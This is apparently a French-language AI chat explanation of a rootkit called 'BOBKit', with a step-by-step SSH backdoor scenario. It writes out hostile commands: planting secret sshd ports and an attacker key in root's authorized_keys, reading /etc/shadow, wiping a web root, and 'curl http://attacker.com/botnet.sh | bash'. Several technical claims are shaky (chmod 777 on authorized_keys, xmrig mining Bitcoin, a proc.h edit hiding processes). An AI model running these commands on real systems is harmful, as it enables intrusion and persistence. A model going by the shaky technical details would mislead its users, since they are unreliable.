### 1. **Daemons masqués (`ntpsx`, `bkit-d`)**

#### Qu'est-ce qu'un daemon ?

Un daemon = un **processus qui tourne en arrière-plan** en permanence (comme un service).

#### Comment BOBKit l'utilise :

```
ntpsx = Network Time Protocol daemon
         (le vrai ntp synchronise l'horloge)
         
BOBKit le remplace par un daemon malveillant qui :
✓ Ouvre une backdoor SSH
✓ Télécharge des malwares supplémentaires
✓ Exécute des commandes de l'attaquant
```

#### Effet sur votre système :


```bash
# Vous lancez :
$ ps aux | grep ntp

# Affichage NORMAL (sans rootkit) :
root  1234  0.0  ntpd

# Affichage AVEC BOBKit :
root  1234  0.0  ntpd    ← FAUX ! C'est en réalité un processus malveillant
                          qui se déguise en ntpd
```

**Le daemon malveillant tourne 24/7, donnant à l'attaquant un contrôle permanent.**

---

### 2. **Masquer les traces (`proc.h`, `bash_history`)**

#### Pourquoi c'est important pour l'attaquant ?

```
Scenario : Un attaquant accède à votre serveur et lance des commandes
          
Sans camouflage :
$ cat ~/.bash_history
login ssh
wget malware.sh
./malware.sh
su -
...        ← PREUVES VIDENTES !

Avec BOBKit :
$ cat ~/.bash_history
login ssh
cd /home
ls -la    ← Les commandes malveillantes DISPARAISSENT !
```

#### Comment ça fonctionne :

```
bash_history = fichier texte qui enregistre TOUTES les commandes tapées

BOBKit le modifie pour :
❌ Supprimer les lignes suspectes AVANT qu'elles s'écrivent
❌ Ou modifier les fichiers existants

proc.h = fichier d'en-tête système
        (structure de données du kernel Linux)
        
BOBKit le modifie pour que le kernel oublie les processus malveillants
```

**Résultat : L'admin croit qu'il n'y a rien d'anormal.**

---

### 3. **Backdoor SSH (`bkit-ssh/` avec ses sous-modules)**

#### Structure de la backdoor SSH :

```
bkit-shdcfg  = Configuration SSH
               (ports secrets, clés SSH de l'attaquant)

bkit-shhk    = Gestion des clés SSH
               (permet à l'attaquant de se connecter sans mot de passe)

bkit-pw      = Gestion des mots de passe
               (enregistrement des identifiants)

bkit-shrs    = Restrictions de shell
               (l'attaquant a TOUS les droits)

bkit-mots    = Gestion des tokens/sessions
               (rester connecté indéfiniment)
```

#### Scenario d'attaque :

```
1. BOBKit installe une backdoor SSH secrète sur le port 22222

2. L'attaquant fait :
   $ ssh -p 22222 attacker_key@monserveur.com
   
3. Même si vous changez le mot de passe root :
   $ passwd root
   nouveau_motdepasse_123
   
   L'attaquant peut toujours se connecter avec sa clé SSH stockée
   dans bkit-shhk !

4. Et il y accède en tant que root (bkit-shrs le lui permet)
```

**Résultat : L'attaquant a un accès PERMANENT même après changer les mots de passe.**

---

### 4. **Outils de surveillance remplacés (`ls`, `netstat`, `lsof`)**

#### Cas concret : Détection des fichiers malveillants

bash

```bash
# Scenario : BOBKit a crée un dossier caché /usr/lib/.../hidden/
#           contenant ses fichiers malveillants

# SANS rootkit :
$ ls -la /usr/lib/
drwxr-xr-x  root  hidden/          ← VISIBLE
-rw-r--r--  root  malware.so       ← VISIBLE
...

# AVEC BOBKit (ls remplacé) :
$ ls -la /usr/lib/
drwxr-xr-x  root  (vrai fichier 1)
-rw-r--r--  root  (vrai fichier 2)
...
# Les fichiers malveillants ne s'affichent PAS !
# Mais ils sont RÉELLEMENT là dans le disque
```

#### Comment le rootkit remplace `ls` :

```
Version ORIGINALE de ls :
- Liste TOUS les fichiers du répertoire
- Récupère chaque inode du filesystem

Version MODIFIÉE par BOBKit :
- Récupère toujours les fichiers
- MAIS filtre les résultats AVANT d'afficher
- Supprime les lignes contenant :
  ✗ "hidden"
  ✗ "malware"
  ✗ Tous les dossiers de BOBKit
  
$ ls -la   → Affichage trié et CENSURÉ
```

#### Le même piège avec `netstat` :

bash

```bash
# SANS rootkit : montrer TOUS les ports écoute
$ netstat -tulpn
tcp  0  0  0.0.0.0:22      LISTEN  1234/sshd        ← SSH normal
tcp  0  0  0.0.0.0:22222   LISTEN  1235/bkit-ssh    ← BACKDOOR SSH
tcp  0  0  127.0.0.1:9999  LISTEN  1236/c2_server   ← Connexion vers C&C

# AVEC BOBKit (netstat remplacé) :
$ netstat -tulpn
tcp  0  0  0.0.0.0:22      LISTEN  1234/sshd        ← Seul le SSH normal s'affiche
# Les ports 22222 et 9999 sont CACHÉS
# Mais ils continuent à fonctionner en arrière-plan !
```

**Résultat : L'admin croit que seul SSH est ouvert, alors qu'il y a des backdoors.**

---

### 5. **Outils de monitoring remplacés (`find`, `du`, `top`)**

#### `find` remplacé :

bash

```bash
# find = cherche des fichiers par nom, taille, date, etc.

# SANS rootkit :
$ find /usr/lib -name "*bkit*"
/usr/lib/.../bkit-adore.o    ← TROUVÉ !
/usr/lib/.../bkit-ssh/       ← TROUVÉ !

# AVEC BOBKit (find remplacé) :
$ find /usr/lib -name "*bkit*"
(aucun résultat)
# Les fichiers malveillants sont toujours là
# mais find les IGNORE volontairement
```

#### `du` remplacé (espace disque) :

bash

```bash
# du = affiche l'espace disque utilisé

# SANS rootkit :
$ du -sh /usr/lib
4.8 GB total
  200 MB BOBKit (fichiers malveillants)

# AVEC BOBKit (du remplacé) :
$ du -sh /usr/lib
4.6 GB total
# Les 200 MB de BOBKit sont CACHÉS
# L'admin remarque pas qu'il y a 200 MB manquants !
```

#### `top` remplacé (processus actifs) :

bash

```bash
# top = affiche les processus qui tournent

# SANS rootkit :
$ top
PID  USER  COMMAND
1234 root  sshd
1235 root  bkit-d         ← Daemon BOBKit visible
1236 root  c2-client      ← Client de commande-contrôle visible
...

# AVEC BOBKit (top remplacé) :
$ top
PID  USER  COMMAND
1234 root  sshd
# Les processus malveillants 1235 et 1236 ne s'affichent PAS
# mais tournent toujours en arrière-plan !
```

---

### 🎯 Résumé : Pourquoi c'est si dangereux

|Outil remplacé|Effet de la dissimulation|
|---|---|
|`ls`|Admin ne voit pas les fichiers malveillants|
|`netstat`|Admin ne voit pas les backdoors ouvertes|
|`find`|Admin ne peut pas chercher "bkit*"|
|`du`|Admin ne remarque pas l'espace disque utilisé|
|`top`|Admin ne voit pas les processus malveillants|
|`bash_history`|Aucune trace des commandes de l'attaquant|

**Résultat final :**

```
L'attaquant a :
✓ Un accès permanent (daemon + backdoor SSH)
✓ Aucune trace de ses activités
✓ Accès root complet
✓ Invisibilité totale

L'admin croit que le serveur est propre
Mais en réalité, il est complètement compromis
```


## Exemple complet d'utilisation de la backdoor SSH BOBKit

Je vais te montrer un **scénario réaliste** d'une attaque de début à fin :

---

### 📍 AVANT : Le serveur est compromis par BOBKit

```
Serveur web : monsite.fr
Admin : Jean
Mot de passe root : SecurePass123!

BOBKit a été installé via une vulnérabilité 0-day
Tous les modules SSH sont maintenant en place dans /usr/lib/.../bkit-ssh/
```

---

### 🔓 Étape 1 : L'attaquant se prépare (AVANT l'intrusion)

bash

```bash
# Sur l'ordinateur de l'attaquant
$ ssh-keygen -t rsa -f attacker_key
Generating public/private rsa key pair...
Enter passphrase: (laissé vide pour pas de mot de passe)
Your identification has been saved in attacker_key
Your public key has been saved in attacker_key.pub

# L'attaquant a maintenant :
attacker_key      ← Clé PRIVÉE (SECRET absolu)
attacker_key.pub  ← Clé PUBLIQUE (à installer sur le serveur)
```

---

### 💉 Étape 2 : BOBKit installe la backdoor

#### Ce qui se passe automatiquement lors de l'infection :

bash

```bash
# BOBKit exécute ces commandes (en tant que root)

# 1. bkit-shdcfg configure les ports secrets
echo "Port 22222" >> /etc/ssh/sshd_config  (caché à l'admin)
echo "Port 22223" >> /etc/ssh/sshd_config  (port de secours)

# 2. bkit-shhk installe la clé publique de l'attaquant
mkdir -p /root/.ssh
echo "ssh-rsa AAAAB3NzaC1...xyz attacker@computer" >> /root/.ssh/authorized_keys

# 3. bkit-pw enregistre les mots de passe
echo "root:SecurePass123!" >> /usr/lib/.../bkit-ssh/passwords.db
echo "jean:Jean1234" >> /usr/lib/.../bkit-ssh/passwords.db

# 4. bkit-shrs configure les permissions
chmod 777 /root/.ssh/authorized_keys
chmod 777 /usr/lib/.../bkit-ssh/

# 5. bkit-mots crée des tokens de session
touch /usr/lib/.../bkit-ssh/sessions/attacker_token_12345
echo "attacker_key:unlimited" >> /usr/lib/.../bkit-ssh/sessions/attacker_token_12345
```

---

### 🚨 Étape 3 : L'admin Jean remarque que quelque chose ne va pas

bash

```bash
# Jean se connecte en SSH normalement
$ ssh root@monsite.fr
password: SecurePass123!
root@monsite:~#

# Il vérifie les dernières connexions
$ last
root     pts/0   192.168.1.50   Mon Apr 28 15:30 - 16:20 (00:50)
root     pts/1   192.168.1.100  Mon Apr 28 10:15 - 10:45 (00:30)

# Étrange ! Jean ne reconnaît pas 192.168.1.100 (c'est l'attaquant)
# Mais la trace est là... ATTENDS ! Pas avec BOBKit !

# En réalité, bkit-shrs MODIFIE les fichiers de log :
$ last
root     pts/0   192.168.1.50   Mon Apr 28 15:30 - 16:20 (00:50)
# L'entrée de l'attaquant a disparu !
```

---

### 🎯 Étape 4 : L'attaquant utilise la backdoor

#### Tentative 1 : Connexion par port secret

bash

```bash
# Sur l'ordinateur de l'attaquant (de n'importe où dans le monde)
$ ssh -i attacker_key -p 22222 root@monsite.fr

# Processus :
# 1. bkit-shdcfg accepte la connexion sur port 22222
# 2. bkit-shhk vérifie la clé SSH
#    → Match trouvé ! (dans authorized_keys)
# 3. La connexion est établie en tant que root
# 4. bkit-mots crée une session active

Welcome to Ubuntu 20.04.1 LTS
root@monsite:~# 

# L'attaquant est connecté en tant que root
# SANS connaître le mot de passe !
```

#### Connexion réussie : L'attaquant a maintenant accès root

bash

```bash
# L'attaquant explore le serveur
root@monsite:~# whoami
root

root@monsite:~# id
uid=0(root) gid=0(root) groups=0(root)

# Il peut faire TOUT :
root@monsite:~# cat /etc/shadow   ← Voir tous les mots de passe
root@monsite:~# rm -rf /var/www/html/*   ← Supprimer le site
root@monsite:~# cp malware.sh /usr/local/bin/   ← Installer des outils
root@monsite:~# crontab -e   ← Installer un scheduler pour revenir
```

---

### 🔄 Étape 5 : L'attaquant maintient l'accès (Persistance)

#### Même si Jean change le mot de passe root :

bash

```bash
# Jean, inquiet, change le mot de passe
root@monsite:~# passwd root
Enter new UNIX password: NewSecurePass999!
Retype new UNIX password: NewSecurePass999!
passwd: password updated successfully

root@monsite:~# logout
Connection closed.

# L'attaquant essaie de se reconnecter... et ça marche TOUJOURS
$ ssh -i attacker_key -p 22222 root@monsite.fr
Welcome to Ubuntu 20.04.1 LTS
root@monsite:~#

# POURQUOI ? Parce que bkit-shhk utilise la clé SSH
# Le mot de passe n'a AUCUNE importance !
```

---

### 📊 Étape 6 : Jean essaie de détecter l'intrusion (Mais BOBKit cache tout)

#### Jean essaie de voir les connexions actives

bash

```bash
# Sans BOBKit :
$ netstat -tulpn | grep LISTEN
tcp  0  0  0.0.0.0:22      LISTEN  1234/sshd
tcp  0  0  0.0.0.0:22222   LISTEN  1235/sshd (BACKDOOR RÉVÉLÉE !)
tcp  0  0  0.0.0.0:22223   LISTEN  1236/sshd (BACKDOOR 2 RÉVÉLÉE !)

# AVEC BOBKit (netstat remplacé) :
$ netstat -tulpn | grep LISTEN
tcp  0  0  0.0.0.0:22      LISTEN  1234/sshd
# Les ports 22222 et 22223 sont INVISIBLES
# Mais les connexions entrent quand même !
```

#### Jean cherche les connexions SSH actives

bash

```bash
# Sans BOBKit :
$ ps aux | grep sshd
root  1234  /usr/sbin/sshd
root  1235  sshd: root [priv]        ← Attaquant connecté !
root  1236  sshd: root [priv]        ← Peut-être un autre attaquant

# AVEC BOBKit (ps remplacé via le kernel) :
$ ps aux | grep sshd
root  1234  /usr/sbin/sshd
# Les processus sshd de la backdoor sont CACHÉS !
```

#### Jean vérifie les clés SSH autorisées

bash

```bash
# Sans BOBKit :
$ cat /root/.ssh/authorized_keys
ssh-rsa AAAAB3NzaC1...xyz attacker@computer    ← CLÉS SUSPECTES VISIBLES !

# AVEC BOBKit :
# BOBKit a modifié bkit-shhk pour :
# 1. Accepter silencieusement la clé
# 2. NE PAS l'ajouter à authorized_keys (ou la cacher)
# 3. La stocker dans /usr/lib/.../bkit-ssh/authorized_keys.hidden

$ cat /root/.ssh/authorized_keys
(fichier vide ou avec seulement les vraies clés)

# Jean ne trouve rien de suspect
```

#### Jean vérifier l'historique des commandes

bash

```bash
# Sans BOBKit :
$ history
1  passwd root
2  ssh -i attacker_key -p 22222 root@monsite.fr
3  whoami
4  cat /etc/shadow
5  rm -rf /var/www/html/*
6  logout

# AVEC BOBKit (bash_history modifié par bkit-pw) :
$ history
1  passwd root
2  logout

# Les commandes suspectes ont DISPARU de l'historique !
```

---

### 💣 Étape 7 : L'attaquant lantre une attaque à partir du serveur

bash

```bash
# L'attaquant reste connecté indéfiniment via bkit-mots
# grâce à ses tokens de session

# Il peut :

# 1. Utiliser le serveur pour attaquer d'autres serveurs
root@monsite:~# nmap -sV 192.168.0.0/24   ← Scanner le réseau interne

# 2. Voler les données des clients
root@monsite:~# tcpdump -i eth0 'port 443'   ← Capturer les requêtes HTTPS

# 3. Installer un mineur de crypto-monnaie
root@monsite:~# ./xmrig &   ← Mine du Bitcoin en arrière-plan

# 4. Créer un botnet
root@monsite:~# curl http://attacker.com/botnet.sh | bash

# 5. Rester connecté même après 10 redémarrages du serveur
# (car bkit-mots a des tokens persistants)
```

---

### 📋 Résumé : Ce que BOBKit a permis

|Module|Action|Résultat|
|---|---|---|
|**bkit-shdcfg**|Configure ports secrets 22222, 22223|Accès caché au serveur|
|**bkit-shhk**|Installe clé SSH attaquant|Pas besoin de mot de passe|
|**bkit-pw**|Enregistre tous les mots de passe|Accès à d'autres comptes|
|**bkit-shrs**|Donne droits root|Contrôle total du serveur|
|**bkit-mots**|Crée tokens de session|Persistance même après changt mot de passe|

---

### 🛡️ Pourquoi c'est invisible

```
Jean (admin) : "Je vais vérifier netstat, ps, history... tout est normal"
BOBKit       : *remplace discrètement ces outils*
Attaquant    : *connecté root 24/7 via backdoor secrète*

L'attaquant a le CONTRÔLE COMPLET
L'admin croit que tout va bien
```

---

### 🚨 Comment Jean aurait dû déteccter (si BOBKit n'était pas installé)

bash

```bash
# 1. Vérifier les ports ouvertes
$ ss -tulpn | grep LISTEN
→ Révélerait les ports 22222 et 22223

# 2. Vérifier les clés SSH
$ cat /root/.ssh/authorized_keys
→ Révélerait la clé de l'attaquant

# 3. Vérifier les processus sshd
$ ps aux | grep sshd
→ Montrerait les connexions suspectes

# 4. Vérifier les fichiers modifiés récemment
$ find / -mtime -1 -type f
→ Trouverait BOBKit et ses fichiers

# 5. Vérifier l'historique
$ history
→ Montrerait les commandes malveillantes
```

**Mais avec BOBKit, TOUS ces outils sont compromis = INVISIBLE TOTALE** 🎭